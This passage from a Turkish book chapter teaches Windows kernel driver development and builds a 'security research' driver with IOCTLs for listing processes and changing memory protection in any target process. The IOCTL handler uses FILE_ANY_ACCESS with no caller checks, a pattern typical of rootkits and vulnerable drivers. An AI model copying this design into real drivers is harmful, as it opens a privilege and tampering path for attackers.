> *"Ring 3'te ne yaparsanız yapın, Ring 0 sizi durdurabilir. Ama Ring 0'da siz kimseyi durdurabilirsiniz. Kernel driver yazmak, işletim sisteminin tanrısı olmak demektir — ve bu gücün sorumluluğu çok büyüktür."*

---

## 15.0 — Bu Bölümde Ne Öğreneceksin?

Bu bölüm kitabın **en ağır ve en önemli** bölümüdür. Şimdiye kadar Ring 3'te (user-mode) çalıştık. Artık **Ring 0'a geçiyoruz**. Kernel driver yazmak, işletim sisteminin en derininde kod çalıştırmak demektir. Bir hata yaptığınızda "segmentation fault" değil, **mavi ekran (BSOD)** alırsınız. Hafızayı bir byte yanlış yazarsanız, tüm sistem çöker.

Bu bölümün sonunda:

- Kernel driver'ın ne olduğunu, nasıl yüklendiğini ve nasıl çalıştığını bileceksin
- WDM (Windows Driver Model) ve KMDF (Kernel-Mode Driver Framework) arasındaki farkı anlayacaksın
- `DriverEntry`, `DriverUnload`, IRP dispatch fonksiyonlarını yazabileceksin
- User-mode ↔ kernel-mode arasında **IOCTL** ile haberleşme kurabileceksin
- Kernel'den process listesi okuyacak, bellek korumalarını değiştirecek, callback kaydedecek gerçek driver'lar yazacaksın
- Driver imzalama, test signing, debug yapılandırmasını bileceksin

---

## 15.1 — Kernel Driver Nedir?

### 🏘️ Köylü Mantığı

Bir şehrin altyapısını düşünün. Yollar, su boruları, elektrik hatları — bunlar "kernel" altyapısıdır. Normal vatandaşlar (user-mode programlar) bu altyapıyı kullanır ama doğrudan müdahale edemez.

Bir kernel driver, bu altyapıya **yeni bir boru hattı** eklemek gibidir. Siz artık belediye mühendisisiniz:
- Su basıncını (bellek korumalarını) ayarlayabilirsiniz
- Yeni yollar (cihazlar) açabilirsiniz  
- Trafiği (process'leri) izleyebilirsiniz
- Elektriği (CPU talimatlarını) doğrudan kontrol edebilirsiniz

Ama bir boru yanlış bağlanırsa? Tüm mahalle sular altında kalır (**BSOD**).

### 🔬 Teknik Derinlik

#### 15.1.1 — Driver Türleri

Windows'ta üç ana driver modeli vardır:

| Model | Ne Zaman | Karmaşıklık | Modern mi? |
|-------|----------|------------|-----------|
| **WDM** (Windows Driver Model) | Düşük seviye, donanıma yakın | Yüksek — her şeyi kendin yönetirsin | Eski ama hâlâ aktif |
| **KMDF** (Kernel-Mode Driver Framework) | Orta seviye, çoğu driver için | Orta — framework yardım eder | Önerilen |
| **UMDF** (User-Mode Driver Framework) | USB, sensör gibi basit cihazlar | Düşük — user-mode'da çalışır | En güvenli |

Bu bölümde **WDM** ile başlayacağız çünkü:
1. Her şeyin nasıl çalıştığını **gerçekten** anlamanı istiyoruz
2. KMDF, WDM'nin üstüne inşa edilmiş bir soyutlamadır — alttakini bilmeden üsttekini anlayamazsın
3. Security research'te karşılaştığın driver'ların çoğu WDM tabanlıdır

#### 15.1.2 — Driver'ın Yaşam Döngüsü

```
1. YÜKLEME (DriverEntry çağrılır)
│
│  → DriverObject yapısı kernel tarafından oluşturulur
│  → DriverEntry'de:
│       · Device Object oluşturulur (IoCreateDevice)
│       · Symbolic Link oluşturulur (IoCreateSymbolicLink)
│       · IRP dispatch fonksiyonları kaydedilir
│       · Unload fonksiyonu kaydedilir
│
▼
2. ÇALIŞMA (IRP'ler işlenir)
│
│  → User-mode program DeviceIoControl() çağırır
│  → I/O Manager IRP oluşturur
│  → Driver'ın dispatch fonksiyonu IRP'yi işler
│  → Sonuç user-mode'a döndürülür
│
▼
3. KALDIRILMA (DriverUnload çağrılır)
│
│  → Symbolic Link silinir
│  → Device Object silinir
│  → Kaynaklar serbest bırakılır
│  → Driver bellekten kaldırılır
```

#### 15.1.3 — Temel Kernel Nesneleri

| Nesne | Yapı | Görev |
|-------|------|-------|
| **DRIVER_OBJECT** | Kernel tarafından oluşturulur | Driver'ı temsil eder. Dispatch tablosu, DriverUnload pointer'ı burada. |
| **DEVICE_OBJECT** | IoCreateDevice ile oluşturulur | User-mode'un iletişim kuracağı "uç nokta". Her driver en az bir tane oluşturur. |
| **IRP** (I/O Request Packet) | I/O Manager oluşturur | User-mode'dan gelen her istek bir IRP olarak driver'a ulaşır. |
| **FILE_OBJECT** | CreateFile çağrıldığında oluşur | User-mode'un driver'a açtığı bağlantıyı temsil eder. |

---

## 15.2 — Geliştirme Ortamının Kurulumu

### 🔬 Teknik Detay

Kernel driver geliştirmek için gereken araçlar:

```
1. Visual Studio 2022 (Community yeterli)
   → C++ ile masaüstü geliştirme workload'u

2. Windows Driver Kit (WDK)
   → https://learn.microsoft.com/en-us/windows-hardware/drivers/download-the-wdk
   → Visual Studio uzantısı olarak entegre olur
   → Kernel header'ları (ntddk.h, wdm.h) ve kütüphaneleri sağlar

3. Windows SDK
   → WDK ile birlikte yüklenir

4. Test Makinesi (VM ŞART!)
   → VMware veya Hyper-V
   → BSOD riski nedeniyle ASLA ana makinede test etmeyin!
   → Test Signing Mode aktif olmalı

5. WinDbg Preview (kernel debugging için)
   → Microsoft Store'dan bedava
```

**Test Signing Mode aktifleştirme** (yönetici CMD):

```cmd
bcdedit /set testsigning on
bcdedit /set debug on
bcdedit /dbgsettings serial debugport:1 baudrate:115200
:: Yeniden başlat
shutdown /r /t 0
```

> **⚠ ÖNEMLİ:** Test signing mode, imzasız driver'ların yüklenmesine izin verir. Bu sadece **geliştirme** ortamında kullanılmalıdır. Production'da Microsoft'un WHQL imzası gereklidir. Masaüstünün sağ alt köşesinde "Test Mode" yazısı görünecektir.

---

## 15.3 — İlk Kernel Driver: "Hello Kernel"

### 🏘️ Köylü Mantığı

Her programcının ilk yazılımı "Hello World" olur. Kernel dünyasında da aynısını yapıyoruz — ama burada `printf` yok. Bunun yerine `DbgPrint` var ve çıktıyı görmek için WinDbg veya DebugView kullanmanız gerekir.

### 🔬 Kod ve Açıklama

```c
// hello_kernel.c
// Bu dosya bir kernel-mode driver'dır.
// Derleme: WDK ile Visual Studio'dan veya komut satırından.
// Test: Test signing mode aktif bir VM'de.
//
// NOT: Kernel driver'lar C++ değil, genellikle C ile yazılır.
// C++ exception handling kernel'de desteklenmez.
// new/delete yerine ExAllocatePool2/ExFreePoolWithTag kullanılır.

#include <ntddk.h>   // Kernel-mode temel header

// ═══════════════════════════════════════════════════════════════
// DriverUnload: Driver bellekten kaldırılırken çağrılır
// ═══════════════════════════════════════════════════════════════
// 
// Parametreler:
//   DriverObject → kaldırılacak driver'ın DRIVER_OBJECT yapısı
//
// Bu fonksiyon OLMALIDIR — yoksa driver bir kez yüklenince
// kaldırılamaz (sistem yeniden başlatılana kadar).
//
// Burada yapılması gerekenler:
//   1. Device Object'i sil
//   2. Symbolic Link'i sil
//   3. Ayrılmış belleği serbest bırak
//   4. Kayıtlı callback'leri kaldır
//   5. Çalışan thread'leri durdur
//   6. Timer'ları iptal et
//
// Bir kaynağı serbest bırakmayı UNUTURSANIZ = bellek sızıntısı
// (kernel'de bu çok daha tehlikelidir, çünkü nonpaged pool sınırlıdır)
//
VOID DriverUnload(_In_ PDRIVER_OBJECT DriverObject)
{
    // UNREFERENCED_PARAMETER: Kullanılmayan parametrelere 
    // derleyici uyarısını bastırır
    UNREFERENCED_PARAMETER(DriverObject);
    
    // DbgPrint: Kernel'in printf'i
    // Çıktı WinDbg veya DebugView ile görüntülenir
    // %wZ → UNICODE_STRING yazdırma formatı
    DbgPrint("[HelloKernel] Driver kaldiriliyor...\n");
    DbgPrint("[HelloKernel] Tum kaynaklar serbest birakildi.\n");
}

// ═══════════════════════════════════════════════════════════════
// DriverEntry: Kernel driver'ın main() fonksiyonu
// ═══════════════════════════════════════════════════════════════
//
// Parametreler:
//   DriverObject → kernel'in bu driver için oluşturduğu yapı
//   RegistryPath → driver'ın registry anahtarının yolu
//                   (HKLM\SYSTEM\CurrentControlSet\Services\<DriverName>)
//
// Dönüş:
//   STATUS_SUCCESS → driver başarıyla yüklendi
//   Diğer NTSTATUS → yükleme başarısız, driver kaldırılır
//
// IRQL: PASSIVE_LEVEL'da çağrılır (normal thread bağlamı)
// Bu demek ki: Pageable belleğe erişebilirsiniz, uyuyabilirsiniz (KeWaitFor*),
// ve tüm kernel API'lerini çağırabilirsiniz.
//
NTSTATUS DriverEntry(
    _In_ PDRIVER_OBJECT  DriverObject,
    _In_ PUNICODE_STRING RegistryPath
)
{
    UNREFERENCED_PARAMETER(RegistryPath);
    
    DbgPrint("[HelloKernel] ═══════════════════════════════════\n");
    DbgPrint("[HelloKernel] Driver yukleniyor!\n");
    DbgPrint("[HelloKernel] DriverObject adresi : %p\n", DriverObject);
    DbgPrint("[HelloKernel] Registry yolu        : %wZ\n", RegistryPath);
    DbgPrint("[HelloKernel] IRQL                 : %d (PASSIVE=%d)\n", 
             KeGetCurrentIrql(), PASSIVE_LEVEL);
    DbgPrint("[HelloKernel] Process ID            : %llu\n", 
             (ULONGLONG)PsGetCurrentProcessId());
    DbgPrint("[HelloKernel] Thread ID             : %llu\n", 
             (ULONGLONG)PsGetCurrentThreadId());
    DbgPrint("[HelloKernel] ═══════════════════════════════════\n");
    
    // Unload fonksiyonunu kaydet
    DriverObject->DriverUnload = DriverUnload;
    
    return STATUS_SUCCESS;
}
```

**Driver'ı yükleme ve test etme:**

```cmd
:: 1. Driver'ı servise kaydet (yönetici CMD):
sc create HelloKernel type= kernel binPath= C:\Drivers\hello_kernel.sys

:: 2. Driver'ı başlat:
sc start HelloKernel

:: 3. DebugView'da (Sysinternals) çıktıyı gör:
::    → "Capture Kernel" seçeneğini aktif et
::    → [HelloKernel] mesajlarını göreceksiniz

:: 4. Driver'ı durdur:
sc stop HelloKernel

:: 5. Servisi sil:
sc delete HelloKernel
```

---

## 15.4 — Device Object ve Symbolic Link: User-Mode Kapısı

### 🏘️ Köylü Mantığı

Driver'ı yükledin ama user-mode programın onunla nasıl konuşacak? Bir dükkân açtığını düşün: dükkânın var ama tabelası yok, kapısı yok. Müşteri bulamaz.

- **Device Object** = dükkânın kendisi
- **Symbolic Link** = dükkânın tabelası (user-mode'un görebileceği isim)

User-mode programın `CreateFile("\\\\.\\MyDriver")` çağrısıyla driver'a bağlanabilmesi için her ikisi de gereklidir.

### 🔬 Kod: Device ve Link Oluşturma

```c
// device_driver.c — User-mode ile haberleşebilen kernel driver
// Bu driver, UserMode'dan erişilebilen bir cihaz oluşturur

#include <ntddk.h>

// Cihaz ve symbolic link isimleri
// \Device\ → kernel namespace (sadece kernel erişir)
// \DosDevices\ → user-mode namespace (\\.\ prefix ile erişilir)
#define DEVICE_NAME    L"\\Device\\MySecDriver"
#define SYMBOLIC_NAME  L"\\DosDevices\\MySecDriver"

// Global device object pointer — DriverUnload'da silmek için
PDEVICE_OBJECT g_DeviceObject = NULL;

// ── IRP Dispatch: Create (dosya açma) ──
// User-mode CreateFile() çağrıldığında bu fonksiyon tetiklenir
NTSTATUS DispatchCreate(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    
    DbgPrint("[SecDriver] Client baglandi. PID: %llu\n",
             (ULONGLONG)PsGetCurrentProcessId());
    
    // IRP'yi "başarılı" olarak tamamla
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0; // Transfer edilen byte sayısı
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    // IO_NO_INCREMENT: thread önceliğini artırma
    // (disk gibi yavaş cihazlarda IO_DISK_INCREMENT kullanılır)
    
    return STATUS_SUCCESS;
}

// ── IRP Dispatch: Close (dosya kapatma) ──
// User-mode CloseHandle() çağrıldığında tetiklenir
NTSTATUS DispatchClose(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    
    DbgPrint("[SecDriver] Client baglanti kapatti.\n");
    
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    
    return STATUS_SUCCESS;
}

VOID DriverUnload(PDRIVER_OBJECT DriverObject)
{
    UNREFERENCED_PARAMETER(DriverObject);
    
    // 1. Symbolic link'i sil
    UNICODE_STRING symLink;
    RtlInitUnicodeString(&symLink, SYMBOLIC_NAME);
    IoDeleteSymbolicLink(&symLink);
    DbgPrint("[SecDriver] Symbolic link silindi.\n");
    
    // 2. Device object'i sil
    if (g_DeviceObject) {
        IoDeleteDevice(g_DeviceObject);
        DbgPrint("[SecDriver] Device object silindi.\n");
    }
    
    DbgPrint("[SecDriver] Driver basariyla kaldirildi.\n");
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);
    NTSTATUS status;
    
    DbgPrint("[SecDriver] DriverEntry basladi.\n");
    
    // ── 1. Device Object oluştur ──
    UNICODE_STRING devName;
    RtlInitUnicodeString(&devName, DEVICE_NAME);
    
    // IoCreateDevice parametreleri:
    //   DriverObject    → bu driver'a ait
    //   0               → DeviceExtension boyutu (ek veri alanı)
    //   &devName        → cihaz adı (\Device\MySecDriver)
    //   FILE_DEVICE_UNKNOWN → genel amaçlı cihaz tipi
    //   0               → cihaz özellikleri (bayraklar)
    //   FALSE           → exclusive değil (birden fazla handle açılabilir)
    //   &g_DeviceObject → oluşturulan device object pointer'ı
    status = IoCreateDevice(
        DriverObject,
        0,
        &devName,
        FILE_DEVICE_UNKNOWN,
        0,
        FALSE,
        &g_DeviceObject
    );
    
    if (!NT_SUCCESS(status)) {
        DbgPrint("[SecDriver] IoCreateDevice BASARISIZ: 0x%X\n", status);
        return status;
    }
    DbgPrint("[SecDriver] Device olusturuldu: %wZ\n", &devName);
    
    // ── 2. Symbolic Link oluştur ──
    // User-mode \\.\MySecDriver ile bu device'a erişecek
    UNICODE_STRING symLink;
    RtlInitUnicodeString(&symLink, SYMBOLIC_NAME);
    
    status = IoCreateSymbolicLink(&symLink, &devName);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[SecDriver] IoCreateSymbolicLink BASARISIZ: 0x%X\n", status);
        IoDeleteDevice(g_DeviceObject);
        return status;
    }
    DbgPrint("[SecDriver] Symbolic link olusturuldu: %wZ\n", &symLink);
    
    // ── 3. IRP Dispatch fonksiyonlarını kaydet ──
    // MajorFunction dizisi: Her IRP tipi için ayrı handler
    DriverObject->MajorFunction[IRP_MJ_CREATE] = DispatchCreate;
    DriverObject->MajorFunction[IRP_MJ_CLOSE]  = DispatchClose;
    
    // Unload kaydı
    DriverObject->DriverUnload = DriverUnload;
    
    DbgPrint("[SecDriver] Driver hazir! \\\\.\\MySecDriver ile erisilebilir.\n");
    
    return STATUS_SUCCESS;
}
```

---

## 15.5 — IRP (I/O Request Packet): User-Kernel Haberleşmenin Kalbi

### 🏘️ Köylü Mantığı

Bir restoran düşünün. Müşteri (user-mode) garson'a (I/O Manager) sipariş verir. Garson, siparişi bir **fiş** (IRP) üzerine yazar ve mutfağa (driver) iletir. Mutfak siparişi hazırlar, fişe "tamamlandı" yazar ve garsona geri verir. Garson da müşteriye servis yapar.

IRP o fiştir — içinde ne istendiği, parametreler ve sonuç bilgisi bulunur.

### 🔬 IRP Yapısı (Detaylı)

```c
// IRP'nin önemli alanları:

typedef struct _IRP {
    // ... (çok sayıda alan var, kritik olanlar:)
    
    IO_STATUS_BLOCK IoStatus;
    //   .Status      → NTSTATUS sonuç kodu
    //   .Information → Transfer edilen byte sayısı
    
    PVOID AssociatedIrp.SystemBuffer;
    //   METHOD_BUFFERED kullanıldığında:
    //   Kernel otomatik olarak user buffer'ını kopyalar
    //   Hem input hem output için bu alan kullanılır
    
    PVOID UserBuffer;
    //   METHOD_NEITHER kullanıldığında:
    //   User-mode buffer'ın ham pointer'ı (dikkatli kullan!)
    
    PMDL MdlAddress;
    //   METHOD_IN_DIRECT / METHOD_OUT_DIRECT kullanıldığında:
    //   Memory Descriptor List — fiziksel sayfaları tanımlar
    
    // Tail.Overlay.CurrentStackLocation → IO_STACK_LOCATION
    //   Mevcut driver'a ait paramerteler burada
} IRP;

// IO_STACK_LOCATION: Her driver'ın IRP'deki kendi bölümü
typedef struct _IO_STACK_LOCATION {
    UCHAR MajorFunction;    // IRP_MJ_CREATE, IRP_MJ_DEVICE_CONTROL, vs.
    UCHAR MinorFunction;    // Alt fonksiyon kodu
    union {
        struct {
            ULONG OutputBufferLength;  // Çıkış buffer boyutu
            ULONG InputBufferLength;   // Giriş buffer boyutu
            ULONG IoControlCode;       // IOCTL kodu
        } DeviceIoControl;
        // ... diğer union üyeleri
    } Parameters;
} IO_STACK_LOCATION;
```

**IRP Major Function kodları:**

| Sabit | Tetikleyen Win32 API | Açıklama |
|-------|---------------------|----------|
| `IRP_MJ_CREATE` | `CreateFile()` | Driver'a bağlantı açma |
| `IRP_MJ_CLOSE` | `CloseHandle()` | Bağlantı kapatma |
| `IRP_MJ_READ` | `ReadFile()` | Veri okuma |
| `IRP_MJ_WRITE` | `WriteFile()` | Veri yazma |
| `IRP_MJ_DEVICE_CONTROL` | `DeviceIoControl()` | ★ Özel komut gönderme (IOCTL) |
| `IRP_MJ_CLEANUP` | Son handle kapandığında | I/O iptal |
| `IRP_MJ_SHUTDOWN` | Sistem kapanırken | Güvenli kapanış |

---

## 15.6 — IOCTL ile User-Kernel Haberleşme: Tam Çalışan Driver + Client

Bu bölümün ana projesi. User-mode programdan kernel driver'a komut gönder, kernel'den veri al:

### 🔬 Ortak Header (user ve kernel paylaşır):

```c
// common.h — Her iki tarafın da include edeceği ortak tanımlar

#pragma once

// IOCTL kodu oluşturma:
// CTL_CODE(DeviceType, Function, Method, Access)
//
// DeviceType: FILE_DEVICE_UNKNOWN (özel cihaz)
// Function: 0x800'den başla (0x000-0x7FF Microsoft'a ayrılmış)
// Method: Veri transfer yöntemi
// Access: Erişim tipi

// ── Komutlarımız ──

// 1. Process listesi al (kernel → user)
#define IOCTL_GET_PROCESS_LIST \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)

// 2. Belirli PID'nin bellek korumalarını değiştir
#define IOCTL_PROTECT_MEMORY \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)

// 3. Kernel'den sistem bilgisi al
#define IOCTL_GET_KERNEL_INFO \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// 4. Process'i kernel seviyesinde koru (terminate edilemesin)
#define IOCTL_PROTECT_PROCESS \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x803, METHOD_BUFFERED, FILE_ANY_ACCESS)

// ── Paylaşılan veri yapıları ──

typedef struct _PROCESS_INFO_ENTRY {
    ULONG ProcessId;
    ULONG ParentProcessId;
    ULONG ThreadCount;
    CHAR  ImageName[16]; // EPROCESS.ImageFileName 15 char + null
} PROCESS_INFO_ENTRY;

typedef struct _KERNEL_INFO {
    ULONG64 NtoskrnlBase;   // ntoskrnl base adresi
    ULONG64 KernelBuildNumber;
    ULONG   NumberOfProcessors;
    ULONG   CurrentIrql;
    ULONG64 SystemUptime;    // 100-nanosecond cinsinden
} KERNEL_INFO;

typedef struct _MEMORY_PROTECT_REQUEST {
    ULONG  TargetPid;
    ULONG64 Address;
    ULONG  Size;
    ULONG  NewProtection; // PAGE_READWRITE, PAGE_EXECUTE_READ, vs.
} MEMORY_PROTECT_REQUEST;

typedef struct _PROTECT_PROCESS_REQUEST {
    ULONG TargetPid;
    ULONG Enable; // 1 = koru, 0 = korumayı kaldır
} PROTECT_PROCESS_REQUEST;
```

### 🔬 Kernel Driver:

```c
// sec_driver.c — Güvenlik araştırma driver'ı
// 
// Yetenekler:
//   - Kernel'den process listesi okuma (EPROCESS traversal)
//   - Cross-process bellek koruma değiştirme
//   - Sistem bilgisi toplama
//   - Process koruma (OB callback ile terminate engelleme)

#include <ntddk.h>
#include "common.h"

PDEVICE_OBJECT g_DeviceObject = NULL;
PVOID g_ObCallbackHandle = NULL; // OB callback registration handle

// ═══════════════════════════════════════════════════
// Process Listesi: EPROCESS linked list traversal
// ═══════════════════════════════════════════════════
//
// Windows çekirdeği tüm process'leri EPROCESS yapılarının
// ActiveProcessLinks alanı ile bağlı bir linked list'te tutar.
// Bu liste PsActiveProcessHead global değişkeninden başlar.
// NtQuerySystemInformation aslında bu listeyi okuyan bir wrapper'dır.
//
NTSTATUS GetProcessList(PVOID buffer, ULONG bufferSize, PULONG bytesWritten)
{
    PROCESS_INFO_ENTRY* entries = (PROCESS_INFO_ENTRY*)buffer;
    ULONG maxEntries = bufferSize / sizeof(PROCESS_INFO_ENTRY);
    ULONG count = 0;
    
    // PsGetCurrentProcess() → System process (PID 4) EPROCESS'ini döndürür
    // (DriverEntry System process bağlamında çalışır)
    PEPROCESS currentProcess = PsGetCurrentProcess();
    
    // ActiveProcessLinks offset'i — WİNDOWS SÜRÜMÜNE GÖRE DEĞİŞİR!
    // Windows 10/11 22H2 x64 için: 0x448
    // Production'da ZwQuerySystemInformation veya PsLookupProcessByProcessId kullan
    
    // Güvenli yöntem: Her process'i PsLookupProcessByProcessId ile tek tek ara
    // (Offset hardcode etmek kırılgan ve tehlikelidir)
    for (ULONG pid = 4; pid < 65536 && count < maxEntries; pid += 4) {
        PEPROCESS process = NULL;
        NTSTATUS status = PsLookupProcessByProcessId(
            (HANDLE)(ULONG_PTR)pid, &process
        );
        
        if (NT_SUCCESS(status)) {
            entries[count].ProcessId = (ULONG)(ULONG_PTR)PsGetProcessId(process);
            
            // PsGetProcessImageFileName: process adını alır (15 char max)
            // Bu fonksiyon undocumented ama tüm Windows sürümlerinde mevcut
            PCHAR imageName = PsGetProcessImageFileName(process);
            if (imageName) {
                strncpy(entries[count].ImageName, imageName, 15);
                entries[count].ImageName[15] = '\0';
            }
            
            count++;
            
            // ObDereferenceObject: PsLookupProcessByProcessId referans sayacını
            // artırır, işimiz bitince düşürmeliyiz. UNUTURSAK = bellek sızıntısı!
            ObDereferenceObject(process);
        }
    }
    
    *bytesWritten = count * sizeof(PROCESS_INFO_ENTRY);
    DbgPrint("[SecDriver] %lu process listelendi.\n", count);
    
    return STATUS_SUCCESS;
}

// ═══════════════════════════════════════════════════
// Kernel Bilgisi Toplama
// ═══════════════════════════════════════════════════
NTSTATUS GetKernelInfo(KERNEL_INFO* info)
{
    // ntoskrnl base adresi
    // AuxKlibQueryModuleInformation veya doğrudan PsLoadedModuleList'ten alınabilir
    // Basitlik için: ZwQuerySystemInformation class=11 ile alınır
    info->NtoskrnlBase = 0; // Güvenlik nedeniyle şimdilik 0
    
    // Build numarası
    // SharedUserData (0xFFFFF78000000000 kernel'de) üzerinden:
    PCHAR versionDataAddr = (PCHAR)0xFFFFF78000000000;
    // NtBuildNumber kernel export'u:
    extern ULONG NtBuildNumber;
    info->KernelBuildNumber = NtBuildNumber & 0x0000FFFF; // Alt 16 bit = build no
    
    // İşlemci sayısı
    info->NumberOfProcessors = KeQueryActiveProcessorCountEx(ALL_PROCESSOR_GROUPS);
    
    // IRQL (çağrılan bağlamda)
    info->CurrentIrql = KeGetCurrentIrql();
    
    // Sistem uptime
    LARGE_INTEGER uptime;
    KeQueryTickCount(&uptime);
    ULONG increment = KeQueryTimeIncrement();
    info->SystemUptime = uptime.QuadPart * increment;
    
    return STATUS_SUCCESS;
}

// ═══════════════════════════════════════════════════
// IRP Dispatch: DeviceIoControl handler
// ═══════════════════════════════════════════════════
NTSTATUS DispatchIoControl(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    
    PIO_STACK_LOCATION irpSp = IoGetCurrentIrpStackLocation(Irp);
    ULONG ioctl = irpSp->Parameters.DeviceIoControl.IoControlCode;
    ULONG inputLen = irpSp->Parameters.DeviceIoControl.InputBufferLength;
    ULONG outputLen = irpSp->Parameters.DeviceIoControl.OutputBufferLength;
    PVOID buffer = Irp->AssociatedIrp.SystemBuffer; // METHOD_BUFFERED
    
    NTSTATUS status = STATUS_SUCCESS;
    ULONG bytesReturned = 0;
    
    switch (ioctl) {
    
    case IOCTL_GET_PROCESS_LIST:
        DbgPrint("[SecDriver] IOCTL_GET_PROCESS_LIST alindi.\n");
        status = GetProcessList(buffer, outputLen, &bytesReturned);
        break;
    
    case IOCTL_GET_KERNEL_INFO:
        DbgPrint("[SecDriver] IOCTL_GET_KERNEL_INFO alindi.\n");
        if (outputLen >= sizeof(KERNEL_INFO)) {
            status = GetKernelInfo((KERNEL_INFO*)buffer);
            bytesReturned = sizeof(KERNEL_INFO);
        } else {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    
    case IOCTL_PROTECT_MEMORY: {
        DbgPrint("[SecDriver] IOCTL_PROTECT_MEMORY alindi.\n");
        if (inputLen >= sizeof(MEMORY_PROTECT_REQUEST)) {
            MEMORY_PROTECT_REQUEST* req = (MEMORY_PROTECT_REQUEST*)buffer;
            
            // Hedef process'i bul
            PEPROCESS targetProcess = NULL;
            status = PsLookupProcessByProcessId(
                (HANDLE)(ULONG_PTR)req->TargetPid, &targetProcess
            );
            
            if (NT_SUCCESS(status)) {
                // Hedef process'in bağlamına geç
                KAPC_STATE apcState;
                KeStackAttachProcess(targetProcess, &apcState);
                
                // Bellek korumasını değiştir
                PVOID baseAddr = (PVOID)req->Address;
                SIZE_T regionSize = req->Size;
                ULONG oldProtect;
                
                status = ZwProtectVirtualMemory(
                    NtCurrentProcess(),  // Attach ettiğimiz process = current
                    &baseAddr,
                    &regionSize,
                    req->NewProtection,
                    &oldProtect
                );
                
                KeUnstackDetachProcess(&apcState);
                ObDereferenceObject(targetProcess);
                
                DbgPrint("[SecDriver] Bellek koruma degistirildi. "
                         "PID=%lu, Addr=0x%llX, Eski=0x%X, Yeni=0x%X\n",
                         req->TargetPid, req->Address, oldProtect, req->NewProtection);
            }
        } else {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;
    }
    
    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        DbgPrint("[SecDriver] Bilinmeyen IOCTL: 0x%X\n", ioctl);
        break;
    }
    
    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = bytesReturned;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    
    return status;
}

// ── Create / Close handlers (öncekiyle aynı) ──
NTSTATUS DispatchCreate(PDEVICE_OBJECT d, PIRP Irp) {
    UNREFERENCED_PARAMETER(d);
    DbgPrint("[SecDriver] Client PID %llu baglandi.\n",
             (ULONGLONG)PsGetCurrentProcessId());
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

NTSTATUS DispatchClose(PDEVICE_OBJECT d, PIRP Irp) {
    UNREFERENCED_PARAMETER(d);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

// ── DriverUnload ──
VOID DriverUnload(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
    
    UNICODE_STRING symLink;
    RtlInitUnicodeString(&symLink, L"\\DosDevices\\MySecDriver");
    IoDeleteSymbolicLink(&symLink);
    
    if (g_DeviceObject) IoDeleteDevice(g_DeviceObject);
    
    DbgPrint("[SecDriver] Driver kaldirildi.\n");
}

// ── DriverEntry ──
NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);
    
    UNICODE_STRING devName, symLink;
    RtlInitUnicodeString(&devName, L"\\Device\\MySecDriver");
    RtlInitUnicodeString(&symLink, L"\\DosDevices\\MySecDriver");
    
    NTSTATUS status = IoCreateDevice(DriverObject, 0, &devName,
                                      FILE_DEVICE_UNKNOWN, 0, FALSE,
                                      &g_DeviceObject);
    if (!NT_SUCCESS(status)) return status;
    
    status = IoCreateSymbolicLink(&symLink, &devName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(g_DeviceObject);
        return status;
    }
    
    DriverObject->MajorFunction[IRP_MJ_CREATE]         = DispatchCreate;
    DriverObject->MajorFunction[IRP_MJ_CLOSE]          = DispatchClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = DispatchIoControl;
    DriverObject->DriverUnload = DriverUnload;
    
    // I/O yöntemi: DO_BUFFERED_IO → kernel buffer kopyalama kullanır (güvenli)
    g_DeviceObject->Flags |= DO_BUFFERED_IO;
    g_DeviceObject->Flags &= ~DO_DEVICE_INITIALIZING;
    
    DbgPrint("[SecDriver] Driver hazir.\n");
    return STATUS_SUCCESS;
}
```

*Bölüm 15 Part 2'de devam ediyor: User-mode client, kernel callback'ler, process koruma...*


# BÖLÜM 15 (Devam): User-Mode Client, Kernel Callback'ler ve Process Koruma

---

## 15.7 — 🏭 Proje: User-Mode Client — Driver'a Komut Gönder

Bu user-mode programı az önce yazdığımız kernel driver ile haberleşir:

```cpp
// driver_client.cpp
// Derleme: cl /EHsc /W4 /std:c++17 driver_client.cpp
// Kullanım: YÖNETİCİ OLARAK ÇALIŞTIR (driver'a erişim için)
//
// Kernel driver'a IOCTL göndererek:
// 1. Kernel process listesi alır
// 2. Kernel bilgisi toplar
// 3. Bellek korumalarını değiştirir

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <vector>
#include "common.h"

class DriverClient {
private:
    HANDLE hDevice;

public:
    DriverClient() : hDevice(INVALID_HANDLE_VALUE) {}
    
    ~DriverClient() {
        if (hDevice != INVALID_HANDLE_VALUE) {
            CloseHandle(hDevice);
        }
    }

    // ── Driver'a bağlan ──
    // "\\\\.\\MySecDriver" → symbolic link üzerinden device'a eriş
